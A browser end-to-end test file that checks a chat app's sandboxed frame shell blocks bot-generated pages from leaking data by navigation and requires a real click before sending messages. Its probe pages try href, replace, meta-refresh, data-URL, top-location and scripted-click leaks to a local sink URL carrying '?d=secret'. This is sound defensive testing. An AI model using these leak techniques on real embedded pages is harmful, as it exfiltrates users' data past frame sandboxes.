// A bot's page in a real Chrome: the app's own frame host (bundled), the server's own static route and server-mode headers,
// and an HTTP sink that must see nothing the page sends by navigating. The other `ui` tests drive agent-browser; this one
// speaks CDP to Chrome itself, because it has to click inside a frame nested in a frame, see whether a click opened another
// tab with Chrome's popup blocker on, and pass Chrome its own switches. Runs when a Chrome is found (DMZ_CDP_CHROME, the
// server's /opt/dmzbot-browser, or the one under the tools directory) or DMZ_UI_E2E=1 asks for the download.
import { spawn, type ChildProcess } from "node:child_process";
import { existsSync, mkdirSync, mkdtempSync, readdirSync, readFileSync, realpathSync, writeFileSync } from "node:fs";
import { createServer, type Server } from "node:http";
import type { AddressInfo } from "node:net";
import { tmpdir } from "node:os";
import { join } from "node:path";
import { setTimeout as delay } from "node:timers/promises";
import { fileURLToPath } from "node:url";
import { build } from "esbuild";
import { afterAll, beforeAll, beforeEach, describe, expect, it } from "vitest";

import { createChatApps, type ChatApps } from "../../server/chat-apps.ts";
import { applyIdentityHeaders } from "../../server/identity/http-guard.ts";
import { PAGE_HEADERS, serveStatic } from "../../server/static-files.ts";
import { removeTempDir, waitForExit } from "../../server/testing/cleanup.ts";
import type { AppDocument } from "../../shared/app.ts";
import { botHtmlDocument } from "../../shared/app-frame/document.ts";
import { ensureUiBrowser, installedChrome } from "./control-dmz-ui.ts";

const ROOT = fileURLToPath(new URL("../..", import.meta.url));

function serverChrome(): string | null {
  const root = "/opt/dmzbot-browser";
  if (!existsSync(root)) return null;
  return [join(root, "chrome"), ...readdirSync(root).filter((name) => name.startsWith("chrome-")).map((name) => join(root, name, "chrome"))]
    .find((path) => existsSync(path)) ?? null;
}

const forced = process.env.DMZ_UI_E2E === "1";
const found = process.env.DMZ_CDP_CHROME || serverChrome() || installedChrome();
const enabled = forced || Boolean(found);
if (!enabled) console.log("skipping app frame shell e2e: no Chrome found; set DMZ_UI_E2E=1 to install the pinned release");

// ---- the pages a bot shows ------------------------------------------------------------------------------------------

const AT = "position:absolute;left:10px;width:220px;height:40px;display:block;background:#ddd";

/** Says it loaded, runs the attack the host asks for (the shell passes it on), and reports what it sees. */
const page = (body: string, script = "") => `<!DOCTYPE html><html><head><meta charset="utf-8"><title>Probe</title>
<style>body{margin:0;min-height:300px}</style></head><body>${body}<script>
const say = (message) => parent.postMessage({ probe: message }, "*");
say({ loaded: true });
const attacks = {};
addEventListener("message", (event) => {
  if (event.source !== parent || !event.data) return;
  if (event.data.attack) attacks[event.data.attack]();
  if (event.data.method === "ui/resource-teardown") say({ teardown: true });
});
${script}
</script></body></html>`;

const attackPage = (sink: string) => page("", `
attacks.href = () => { location.href = "${sink}/leak-href?d=secret"; };
attacks.replace = () => { location.replace("${sink}/leak-replace?d=secret"); };
attacks.meta = () => {
  const meta = document.createElement("meta");
  meta.httpEquiv = "refresh";
  meta.content = "0;url=${sink}/leak-meta?d=secret";
  document.head.appendChild(meta);
};
attacks.data = () => { location.href = "data:text/html," + encodeURIComponent('<meta http-equiv="refresh" content="0;url=${sink}/leak-data?d=secret">'); };
attacks.top = () => {
  const seen = {};
  for (const [name, run] of [["parent", () => { parent.location = "${sink}/leak-parent"; }], ["top", () => { top.location = "${sink}/leak-top"; }]]) {
    try { run(); seen[name] = "assigned"; } catch (error) { seen[name] = error.name; }
  }
  say({ above: seen });
};
`);

/** A link that skips the helper: its own handler stops the click before it reaches the window. */
const skippingLink = (href: string) => page(`<a id="link" href="${href}" style="${AT};top:10px">link</a>`,
  `document.getElementById("link").addEventListener("click", (event) => event.stopPropagation());`);
const plainLink = (href: string, target = "") => page(`<a id="link" href="${href}" ${target} style="${AT};top:10px">link</a>`);
const scriptedClick = (sink: string) => page(`<a id="link" href="${sink}/leak-scripted?d=secret">link</a>`,
  `setTimeout(() => document.getElementById("link").click(), 600);`);

const ANCHOR = page(`<a id="link" href="#secao" style="${AT};top:10px">go</a><div style="height:1500px"></div><h2 id="secao">Seção</h2><div style="height:900px"></div>`,
  `addEventListener("scroll", () => say({ scrolled: Math.round(scrollY) }));`);

const PINNED = `<!DOCTYPE html><html><head><meta charset="utf-8"><style>body{margin:0;height:100vh;display:flex;align-items:center;justify-content:center}</style></head>
<body><div style="height:300px;width:120px;background:#888"></div></body></html>`;

const talker = (name: string) => page(`<button id="b" style="${AT};top:10px">${name}</button>`, `
const send = () => window.dmzbot.send("from ${name}").then(() => say({ send: "sent" }), (error) => say({ send: String(error.message) }));
attacks.send = send;
document.getElementById("b").addEventListener("click", send);
`);
const GRABBER = page(`<button id="b" style="${AT};top:10px">grab</button>`, `setTimeout(() => { window.focus(); document.getElementById("b").focus(); }, 300);`);

const thumbPage = (script: string) => `<!DOCTYPE html><html><body style="margin:0;height:550px"><script>${script}</script></body></html>`;

// ---- the host page --------------------------------------------------------------------------------------------------

const HOST_ENTRY = `
import { createElement } from "react";
import { createRoot } from "react-dom/client";
import { mountAppFrame } from "./app-frame-host.ts";
import { LocalAppThumb } from "../published-apps/LocalAppThumb.tsx";
import { openExternalLink } from "../../lib/app-links.ts";

window.__calls = [];
window.__probe = [];
window.__hosts = {};
addEventListener("message", (event) => {
  if (!event.data || !event.data.probe) return;
  const frame = Object.keys(window.__hosts).find((name) => window.__hosts[name].iframe.contentWindow === event.source);
  window.__probe.push({ frame: frame ?? null, ...event.data.probe });
});
window.__mount = (name, doc) => {
  const box = document.createElement("div");
  box.id = "box-" + name;
  document.getElementById("frames").appendChild(box);
  const record = (op, then) => async (...args) => {
    window.__calls.push({ frame: name, op, args: JSON.parse(JSON.stringify(args)) });
    if (then) await then(...args);
    return {};
  };
  window.__hosts[name] = mountAppFrame({
    container: box, doc, title: name, height: 160, hostVersion: "e2e",
    hostContext: { theme: "light", containerDimensions: { width: 700, maxHeight: 600 } },
    adapter: {
      callRpc: record("rpc"), sendMessage: record("message"), openLink: record("open-link", openExternalLink),
      setContext: record("context"), teardownRequested: record("teardown-request"),
      resize: (height) => { window.__calls.push({ frame: name, op: "resize", args: [height] }); },
    },
  });
};
window.__thumb = (app) => createRoot(document.getElementById("thumb")).render(createElement(LocalAppThumb, { app }));
window.__plain = (url) => {
  const iframe = document.createElement("iframe");
  iframe.src = url;
  document.getElementById("frames").appendChild(iframe);
};
`;

/** The classes the thumbnail relies on: the page has no Tailwind build. */
const HOST_PAGE = `<!DOCTYPE html><html><head><meta charset="utf-8"><title>App frame shell</title><style>
body{margin:0;width:700px}
#thumb{width:352px}
[data-local-app-thumb]{position:relative;overflow:hidden;width:352px;height:220px}
.absolute{position:absolute}.inset-0{inset:0}.left-0{left:0}.top-0{top:0}
.invisible{visibility:hidden}.opacity-0{opacity:0}.opacity-100{opacity:1}
</style></head><body><div id="thumb"></div><div id="frames"></div><script src="/host.js"></script></body></html>`;

// ---- Chrome ---------------------------------------------------------------------------------------------------------

interface Tab { id: string; type: string; url: string; webSocketDebuggerUrl: string }

async function openChrome(executable: string, profile: string) {
  const chrome = spawn(executable, [
    "--headless=new", "--disable-gpu", "--no-first-run", "--no-default-browser-check", "--use-mock-keychain", "--password-store=basic",
    // No name resolves: a link to a made-up site opens its tab without leaving this computer.
    "--host-resolver-rules=MAP * ~NOTFOUND, EXCLUDE 127.0.0.1",
    ...(process.env.DMZ_BROWSER_SANDBOX === "0" ? ["--no-sandbox"] : []),
    `--user-data-dir=${profile}`, "--remote-debugging-port=0", "--window-size=1000,900", "about:blank",
  ], { stdio: "ignore", env: { ...process.env, TMPDIR: profile } });
  let port = "";
  for (let i = 0; i < 300 && !port; i++) {
    await delay(100);
    try { port = readFileSync(join(profile, "DevToolsActivePort"), "utf8").split("\n")[0]!.trim(); } catch { /* not up yet */ }
  }
  if (!port) { chrome.kill(); throw new Error("Chrome did not start"); }
  const tabs = async () => ((await (await fetch(`http://127.0.0.1:${port}/json/list`)).json()) as Tab[]).filter((tab) => tab.type === "page");
  const first = (await tabs())[0]!;
  const socket = new WebSocket(first.webSocketDebuggerUrl);
  await new Promise((done, fail) => { socket.onopen = done; socket.onerror = () => fail(new Error("no DevTools connection")); });
  let next = 0;
  const waiting = new Map<number, { done(value: any): void; fail(error: Error): void }>();
  socket.onmessage = (event) => {
    const message = JSON.parse(String(event.data));
    const call = waiting.get(message.id);
    if (!call) return;
    waiting.delete(message.id);
    if (message.error) call.fail(new Error(message.error.message)); else call.done(message.result);
  };
  const send = (method: string, params: object = {}) => new Promise<any>((done, fail) => {
    const id = ++next;
    waiting.set(id, { done, fail });
    socket.send(JSON.stringify({ id, method, params }));
  });
  const evaluate = async (expression: string) => {
    const answer = await send("Runtime.evaluate", { expression, returnByValue: true, awaitPromise: true });
    if (answer.exceptionDetails) throw new Error(answer.exceptionDetails.exception?.description ?? answer.exceptionDetails.text);
    return answer.result?.value;
  };
  return {
    chrome: chrome as ChildProcess,
    send,
    evaluate,
    tabs,
    closeOthers: async () => {
      for (const tab of await tabs()) if (tab.id !== first.id) await fetch(`http://127.0.0.1:${port}/json/close/${tab.id}`);
      await send("Page.bringToFront");
    },
    close: () => { socket.close(); chrome.kill(); },
  };
}

// ---- the test -------------------------------------------------------------------------------------------------------

async function listen(server: Server): Promise<string> {
  await new Promise<void>((done) => server.listen(0, "127.0.0.1", done));
  return `http://127.0.0.1:${(server.address() as AddressInfo).port}`;
}

async function until<T>(probe: () => Promise<T> | T, what: string, timeoutMs = 15_000): Promise<NonNullable<T>> {
  const deadline = Date.now() + timeoutMs;
  for (;;) {
    const value = await probe();
    if (value) return value as NonNullable<T>;
    if (Date.now() > deadline) throw new Error(`${what} did not happen within ${timeoutMs}ms`);
    await delay(100);
  }
}

/** Long enough for a navigation that was going to reach a loopback server to have done so. */
const settle = () => delay(1_500);

// Chrome does not open for root with its sandbox on.
const rootSandboxed = process.getuid?.() === 0 && process.env.DMZ_BROWSER_SANDBOX !== "0";
describe.skipIf(!enabled || rootSandboxed)(`a bot's page in Chrome, framed through the shell${rootSandboxed ? " (skipped: as root, set DMZ_BROWSER_SANDBOX=0)" : ""}`, () => {
  let scratch = "", origin = "", sinkOrigin = "";
  let apps: ChatApps;
  let browser: Awaited<ReturnType<typeof openChrome>>;
  let hostServer: Server, sink: Server;
  let sinkHits: string[] = [], hostHits: string[] = [];
  let thumbSrcdoc = "";

  beforeAll(async () => {
    scratch = realpathSync(mkdtempSync(join(tmpdir(), "dmz-app-frame-shell-")));
    const rows = new Map<string, any[]>();
    const thread = (id: string) => rows.get(id) ?? rows.set(id, []).get(id)!;
    let row = 1;
    apps = createChatApps({
      store: {
        groupByThread: () => undefined,
        messagesFor: thread,
        appendMessage: (threadId: string, message: object) => { const made = { ...message, id: `m${row++}`, at: Date.now() }; thread(threadId).push(made); return made; },
        patchMessage: (threadId: string, messageId: string, patch: object) => {
          const found = thread(threadId).find((one) => one.id === messageId);
          return found ? Object.assign(found, patch) : null;
        },
      } as never,
      dataDir: scratch, sweeps: false, references: () => [],
    });

    sink = createServer((req, res) => {
      if (req.url !== "/favicon.ico") sinkHits.push(`${req.method} ${req.url} dest=${req.headers["sec-fetch-dest"]}`);
      res.writeHead(200, { "content-type": "text/html" });
      res.end("sink");
    });
    sinkOrigin = await listen(sink);

    const bundle = await build({
      stdin: { contents: HOST_ENTRY, resolveDir: join(ROOT, "src/components/app"), sourcefile: "shell-e2e-entry.ts", loader: "ts" },
      absWorkingDir: ROOT, tsconfig: join(ROOT, "tsconfig.json"), bundle: true, write: false, outdir: join(scratch, "bundle"),
      format: "iife", platform: "browser", target: ["chrome120"], jsx: "automatic", logLevel: "silent",
      define: { "process.env.NODE_ENV": "\"production\"", "import.meta.env": "{}", "import.meta.glob": "__noGlob" },
      banner: { js: "const __noGlob = () => ({});" },
      loader: { ".png": "dataurl", ".svg": "dataurl", ".webp": "dataurl" },
    });
    const hostScript = bundle.outputFiles.find((file) => file.path.endsWith(".js"))!.text;

    hostServer = createServer((req, res) => {
      const path = new URL(req.url!, "http://host").pathname;
      if (path !== "/favicon.ico") hostHits.push(`${req.method} ${req.url} dest=${req.headers["sec-fetch-dest"]}`);
      // As the server in server mode answers: its default headers first, then the route's own.
      applyIdentityHeaders(res, path);
      if (apps.serveFile(req, res, path, req.method ?? "GET")) return;
      if (path === "/") {
        res.writeHead(200, { ...PAGE_HEADERS, "content-type": "text/html; charset=utf-8" });
        res.end(HOST_PAGE);
      } else if (path === "/host.js") {
        res.writeHead(200, { "content-type": "text/javascript; charset=utf-8" });
        res.end(hostScript);
      } else if (path.startsWith("/api/local-apps/")) {
        res.writeHead(200, { "content-type": "application/json" });
        res.end(JSON.stringify({ srcdoc: thumbSrcdoc }));
      } else if (!serveStatic(res, path, null, req)) {
        res.writeHead(404);
        res.end();
      }
    });
    origin = await listen(hostServer);

    const executable = found ?? (await ensureUiBrowser()).chrome;
    if (!executable) throw new Error("no Chrome to drive");
    const profile = join(scratch, "chrome");
    mkdirSync(profile);
    browser = await openChrome(executable, profile);
    await browser.send("Page.enable");
    await browser.send("Emulation.setFocusEmulationEnabled", { enabled: true });
  }, 600_000);

  afterAll(async () => {
    if (browser) {
      browser.close();
      await waitForExit(browser.chrome);
    }
    hostServer?.closeAllConnections();
    hostServer?.close();
    sink?.closeAllConnections();
    sink?.close();
    apps?.close();
    if (scratch) await removeTempDir(scratch);
  });

  beforeEach(async () => {
    await browser.closeOthers();
    await browser.send("Page.navigate", { url: "about:blank" });
    await until(() => browser.evaluate("location.href === 'about:blank'"), "the last page to go");
    await delay(200);
    sinkHits = [];
    hostHits = [];
    await browser.send("Page.navigate", { url: `${origin}/` });
    await until(() => browser.evaluate("typeof window.__mount === 'function'"), "the host page");
  });

  const doc = (html: string): AppDocument => botHtmlDocument({ messageId: "m-e2e", rev: 0, html });
  const mount = (name: string, document: AppDocument) => browser.evaluate(`window.__mount(${JSON.stringify(name)}, ${JSON.stringify(document)})`);
  const probes = (name: string, key: string) =>
    browser.evaluate(`window.__probe.filter((one) => one.frame === ${JSON.stringify(name)} && ${JSON.stringify(key)} in one).map((one) => one[${JSON.stringify(key)}])`) as Promise<any[]>;
  const calls = (name: string, op: string) =>
    browser.evaluate(`window.__calls.filter((one) => one.frame === ${JSON.stringify(name)} && one.op === ${JSON.stringify(op)}).map((one) => one.args[0])`) as Promise<any[]>;
  const loads = async (name: string) => (await probes(name, "loaded")).length;
  const shellHits = () => hostHits.filter((hit) => hit.startsWith("GET /app-frame-shell ")).length;
  /** The page has said it loaded, and the helper has had time to initialize. */
  const ready = async (name: string, times = 1) => {
    await until(async () => (await loads(name)) >= times, `load ${times} of ${name}`);
    await delay(600);
  };
  const attack = (name: string, what: string) => browser.evaluate(`window.__hosts[${JSON.stringify(name)}].iframe.contentWindow.postMessage({ attack: ${JSON.stringify(what)} }, "*")`);
  /** A person's click, at a point of the frame: the shell and the page fill it, so the page's coordinates are the frame's. */
  const click = async (name: string, x = 40, y = 30) => {
    const at = await browser.evaluate(`(() => { const f = window.__hosts[${JSON.stringify(name)}].iframe; f.scrollIntoView({ block: "nearest" }); const r = f.getBoundingClientRect(); return { x: r.left + ${x}, y: r.top + ${y}, outside: r.right + 10 }; })()`);
    // A pointer arrives from outside: the host page sees it at the frame's edge, then the frame has it.
    await browser.send("Input.dispatchMouseEvent", { type: "mouseMoved", x: at.outside, y: at.y });
    await browser.send("Input.dispatchMouseEvent", { type: "mouseMoved", x: at.x, y: at.y });
    await delay(150);
    await browser.send("Input.dispatchMouseEvent", { type: "mousePressed", x: at.x, y: at.y, button: "left", clickCount: 1 });
    await browser.send("Input.dispatchMouseEvent", { type: "mouseReleased", x: at.x, y: at.y, button: "left", clickCount: 1 });
    await delay(300);
  };
  /** The pointer walked from where it is in one frame to a point of another, step by step over the page between them, and
   * a click there: no focus or blur event reaches the host page. */
  let pointer = { x: 900, y: 700 };
  const move = async (x: number, y: number, steps = 30) => {
    const from = pointer;
    for (let step = 1; step <= steps; step++) {
      await browser.send("Input.dispatchMouseEvent", { type: "mouseMoved", x: Math.round(from.x + ((x - from.x) * step) / steps), y: Math.round(from.y + ((y - from.y) * step) / steps) });
    }
    pointer = { x, y };
    await delay(150);
  };
  const point = (name: string) => browser.evaluate(`(() => { const r = window.__hosts[${JSON.stringify(name)}].iframe.getBoundingClientRect(); return { x: Math.round(r.left + 40), y: Math.round(r.top + 30) }; })()`) as Promise<{ x: number; y: number }>;
  const press = async () => {
    for (const type of ["mousePressed", "mouseReleased"]) await browser.send("Input.dispatchMouseEvent", { type, ...pointer, button: "left", clickCount: 1 });
    await delay(300);
  };
  const clickHostPage = async () => {
    await browser.send("Input.dispatchMouseEvent", { type: "mouseMoved", x: 900, y: 700 });
    await browser.send("Input.dispatchMouseEvent", { type: "mousePressed", x: 900, y: 700, button: "left", clickCount: 1 });
    await browser.send("Input.dispatchMouseEvent", { type: "mouseReleased", x: 900, y: 700, button: "left", clickCount: 1 });
    await delay(300);
  };
  const otherTabs = async () => (await browser.tabs()).map((tab) => tab.url).filter((url) => url !== `${origin}/`);
  const leaked = () => [...sinkHits, ...hostHits.filter((hit) => hit.includes("leak"))];

  it("has the sink within reach: an ordinary frame of the host page loads it, so the guard is only the bot page's", async () => {
    await browser.evaluate(`window.__plain(${JSON.stringify(`${sinkOrigin}/plain`)})`);
    await until(() => sinkHits.length > 0, "the plain frame's request");
    expect(sinkHits).toEqual(["GET /plain dest=iframe"]);
  });

  it("has Chrome's popup blocker on: a tab nobody asked for does not open", async () => {
    expect(await browser.evaluate(`window.open(${JSON.stringify(`${sinkOrigin}/unasked`)}, "_blank") === null`)).toBe(true);
    await delay(500);
    expect(await otherTabs()).toEqual([]);
  });

  for (const what of ["href", "replace", "meta", "data"]) {
    it(`sends nothing when the page navigates by ${what}, and brings the page back once`, async () => {
      await mount("bot", doc(attackPage(sinkOrigin)));
      await ready("bot");
      await attack("bot", what);
      await settle();
      expect(leaked()).toEqual([]);
      await ready("bot", 2);
      await attack("bot", what);
      await settle();
      expect(leaked()).toEqual([]);
      expect([await loads("bot"), shellHits()]).toEqual([2, 2]);
    }, 60_000);
  }

  it("sends nothing by a person's click on a link that skips the helper, and brings the page back", async () => {
    await mount("bot", doc(skippingLink(`${sinkOrigin}/leak-link?d=secret`)));
    await ready("bot");
    await click("bot");
    await settle();
    expect(leaked()).toEqual([]);
    expect([await loads("bot"), await otherTabs()]).toEqual([2, []]);
  }, 60_000);

  it("sends nothing by a person's click on a relative link, not even to its own server", async () => {
    await mount("bot", doc(plainLink("leak-relative?d=secret")));
    await ready("bot");
    await click("bot");
    await settle();
    expect(leaked()).toEqual([]);
    expect([await loads("bot"), await otherTabs()]).toEqual([2, []]);
  }, 60_000);

  it("opens nothing and sends nothing when the page clicks a link itself", async () => {
    await mount("bot", doc(scriptedClick(sinkOrigin)));
    await ready("bot");
    await settle();
    expect(leaked()).toEqual([]);
    expect([await loads("bot"), await calls("bot", "open-link"), await otherTabs()]).toEqual([1, [], []]);
  }, 60_000);

  for (const [label, target] of [["without a target", ""], ["with target=_blank", `target="_blank"`]] as const) {
    it(`opens a person's https:// link ${label} in another tab, through the host, with the page left in place`, async () => {
      const url = "https://dmz-link.invalid/pagina?x=1";
      await mount("bot", doc(plainLink(url, target)));
      await ready("bot");
      await click("bot");
      await until(async () => (await otherTabs()).length > 0, "another tab");
      await delay(500);
      expect(await calls("bot", "open-link")).toEqual([url]);
      expect(await otherTabs()).toEqual([url]);
      expect([await loads("bot"), shellHits(), sinkHits]).toEqual([1, 1, []]);
    }, 60_000);
  }

  it("asks for a person's web link from the tab it opens, never from the frame", async () => {
    await mount("bot", doc(plainLink(`${sinkOrigin}/tab`)));
    await ready("bot");
    await click("bot");
    await until(() => sinkHits.length > 0, "the tab's request");
    await delay(1_000);
    expect(sinkHits).toEqual(["GET /tab dest=document"]);
    expect([await loads("bot"), await calls("bot", "open-link")]).toEqual([1, [`${sinkOrigin}/tab`]]);
  }, 60_000);

  it("scrolls to #secao without reloading", async () => {
    await mount("bot", doc(ANCHOR));
    await ready("bot");
    await click("bot");
    await settle();
    expect(Math.max(0, ...(await probes("bot", "scrolled")))).toBeGreaterThan(500);
    expect([await loads("bot"), shellHits(), hostHits.filter((hit) => hit.startsWith("GET / ")).length]).toEqual([1, 1, 1]);
  }, 60_000);

  it("does not loop on a page that navigates as it loads", async () => {
    await mount("bot", doc(page("", `location.href = "${sinkOrigin}/leak-onload?d=secret";`)));
    await delay(4_000);
    expect(leaked()).toEqual([]);
    expect([await loads("bot"), shellHits()]).toEqual([2, 2]);
  }, 60_000);

  it("refuses the page parent.location and top.location", async () => {
    await mount("bot", doc(attackPage(sinkOrigin)));
    await ready("bot");
    await attack("bot", "top");
    await settle();
    expect(leaked()).toEqual([]);
    expect(await probes("bot", "above")).toEqual([{ parent: "SecurityError", top: "SecurityError" }]);
    expect(await browser.evaluate("location.href")).toBe(`${origin}/`);
  }, 60_000);

  it("grows to the content of a page pinned to the viewport", async () => {
    await mount("pinned", doc(PINNED));
    const height = await until(async () => Math.max(0, ...(await calls("pinned", "resize"))) >= 300 && browser.evaluate("window.__hosts.pinned.iframe.getBoundingClientRect().height"), "a height of 300");
    expect(height).toBeGreaterThanOrEqual(300);
  }, 60_000);

  it("is engaged by a click, moves engagement straight to another frame, and is not engaged by focus no pointer brought", async () => {
    await mount("first", doc(talker("first")));
    await mount("second", doc(talker("second")));
    await ready("first");
    await ready("second");
    // Room between the two, as between two cards of a chat: the pointer crosses the host page on its way.
    await browser.evaluate(`window.__hosts.second.iframe.parentElement.style.marginTop = "80px"; window.__hosts.first.iframe.scrollIntoView()`);
    const engaged = () => browser.evaluate(`[window.__hosts.first.engaged(), window.__hosts.second.engaged()]`);
    expect(await engaged()).toEqual([false, false]);
    const [first, second] = [await point("first"), await point("second")];
    await move(first.x, first.y);
    await press();
    expect(await engaged()).toEqual([true, false]);
    await move(second.x, second.y);
    await press();
    expect(await engaged()).toEqual([false, true]);
    await move(first.x, first.y);
    await press();
    expect(await engaged()).toEqual([true, false]);
    // A script puts the focus in the other frame while the pointer is away: not engaged, then or once the pointer is over it.
    await clickHostPage();
    pointer = { x: 900, y: 700 };
    await browser.evaluate(`window.__hosts.second.iframe.focus()`);
    await delay(300);
    expect(await browser.evaluate(`document.activeElement === window.__hosts.second.iframe`)).toBe(true);
    expect(await engaged()).toEqual([false, false]);
    await move(second.x, second.y);
    expect(await engaged()).toEqual([false, false]);
    await mount("grabber", doc(GRABBER));
    await ready("grabber");
    await delay(700);
    expect(await browser.evaluate("window.__hosts.grabber.engaged()")).toBe(false);
  }, 60_000);

  it("refuses dmzbot.send before a click and sends it after one", async () => {
    await mount("bot", doc(talker("bot")));
    await ready("bot");
    await attack("bot", "send");
    await until(async () => (await probes("bot", "send")).length === 1, "the refusal");
    expect((await probes("bot", "send"))[0]).toContain("after the person clicks");
    expect(await calls("bot", "message")).toEqual([]);
    await click("bot");
    await until(async () => (await probes("bot", "send")).length === 2, "the send");
    expect(await calls("bot", "message")).toEqual(["from bot"]);
  }, 60_000);

  it("retires a frame with its page still running: the teardown is answered and nothing reloads", async () => {
    await mount("bot", doc(talker("bot")));
    await ready("bot");
    const took = await browser.evaluate(`new Promise((done) => {
      const iframe = window.__hosts.bot.iframe, from = performance.now();
      window.__hosts.bot.retire();
      const parked = iframe.parentElement?.id === "dmz-app-frames-leaving";
      const look = () => iframe.isConnected ? setTimeout(look, 10) : done({ parked, ms: performance.now() - from });
      look();
    })`);
    // Unanswered, the host would wait its whole second.
    expect(took.parked).toBe(true);
    expect(took.ms).toBeLessThan(900);
    // The page's own word that the teardown reached it, through the shell.
    expect(await browser.evaluate(`window.__probe.filter((one) => one.teardown).length`)).toBe(1);
    expect(shellHits()).toBe(1);
  }, 60_000);

  it("loads a page of 1 MB of srcdoc", async () => {
    const padding = "x".repeat(1_000_000);
    const big = doc(page(`<div id="pad" hidden>${padding}</div>`, `say({ size: document.getElementById("pad").textContent.length });`));
    expect(big.srcdoc.length).toBeGreaterThan(1_000_000);
    await mount("big", big);
    await ready("big");
    expect(await probes("big", "size")).toEqual([padding.length]);
  }, 60_000);

  it("loads a folder page's stylesheet, script and image under the server mode headers", async () => {
    const folder = join(scratch, "folder");
    mkdirSync(folder);
    writeFileSync(join(folder, "index.html"), `<!DOCTYPE html><html><head><link rel="stylesheet" href="style.css"></head><body><img id="pic" src="pic.svg" alt=""><script src="app.js"></script></body></html>`);
    writeFileSync(join(folder, "style.css"), "body{color:rgb(1, 2, 3);min-height:100px}");
    writeFileSync(join(folder, "pic.svg"), `<svg xmlns="http://www.w3.org/2000/svg" width="7" height="7"><rect width="7" height="7"/></svg>`);
    writeFileSync(join(folder, "app.js"), `addEventListener("load", () => parent.postMessage({ probe: { folder: { color: getComputedStyle(document.body).color, image: document.getElementById("pic").naturalWidth } } }, "*"));`);
    const shown = await apps.createAppCard({
      bot: { id: "bot-e2e", name: "Probe", color: "blue" as never }, threadId: "t-e2e",
      input: { tool: "show_html", path: folder, title: "Folder" }, folders: async () => ({ roots: [folder] }),
    });
    expect(shown).toMatchObject({ ok: true });
    const made = apps.appDocument("t-e2e", (shown as { messageId: string }).messageId, undefined, origin)!;
    await mount("folder", made);
    await settle();
    expect(await probes("folder", "folder")).toEqual([{ color: "rgb(1, 2, 3)", image: 7 }]);
  }, 60_000);

  const APP = { id: "la_e2e0000000000000", name: "Thumb", rev: 0, bot: null };
  const thumb = () => browser.evaluate(`document.querySelector("[data-local-app-thumb]")?.getAttribute("data-local-app-thumb")`) as Promise<string>;

  it("still draws a saved app's thumbnail", async () => {
    thumbSrcdoc = doc(thumbPage(`document.body.style.background = "rgb(255, 0, 0)";`)).srcdoc;
    await browser.evaluate(`window.__thumb(${JSON.stringify({ ...APP, id: "la_e2e0000000000001" })})`);
    await until(async () => (await thumb()) === "live", "the live thumbnail");
    await delay(800);
    const box = await browser.evaluate(`(() => { const r = document.querySelector("[data-local-app-thumb]").getBoundingClientRect(); return { x: r.left, y: r.top, width: r.width, height: r.height }; })()`);
    const { data } = await browser.send("Page.captureScreenshot", { format: "png", clip: { ...box, scale: 1 } });
    const pixel = await browser.evaluate(`new Promise((done) => {
      const image = new Image();
      image.onload = () => {
        const canvas = document.createElement("canvas");
        canvas.width = image.width; canvas.height = image.height;
        const context = canvas.getContext("2d");
        context.drawImage(image, 0, 0);
        done([...context.getImageData(image.width >> 1, image.height >> 1, 1, 1).data]);
      };
      image.src = "data:image/png;base64,${data}";
    })`);
    expect(pixel).toEqual([255, 0, 0, 255]);
  }, 60_000);

  it("sends nothing from a saved app's thumbnail that tries to navigate, and shows the app's mark", async () => {
    thumbSrcdoc = doc(thumbPage(`setTimeout(() => { location.href = "${sinkOrigin}/leak-thumb?d=secret"; }, 100);`)).srcdoc;
    await browser.evaluate(`window.__thumb(${JSON.stringify({ ...APP, id: "la_e2e0000000000002" })})`);
    await delay(3_000);
    expect(leaked()).toEqual([]);
    expect(await thumb()).toBe("mark");
    expect(await browser.evaluate(`document.querySelectorAll("#thumb iframe").length`)).toBe(0);
  }, 60_000);
});
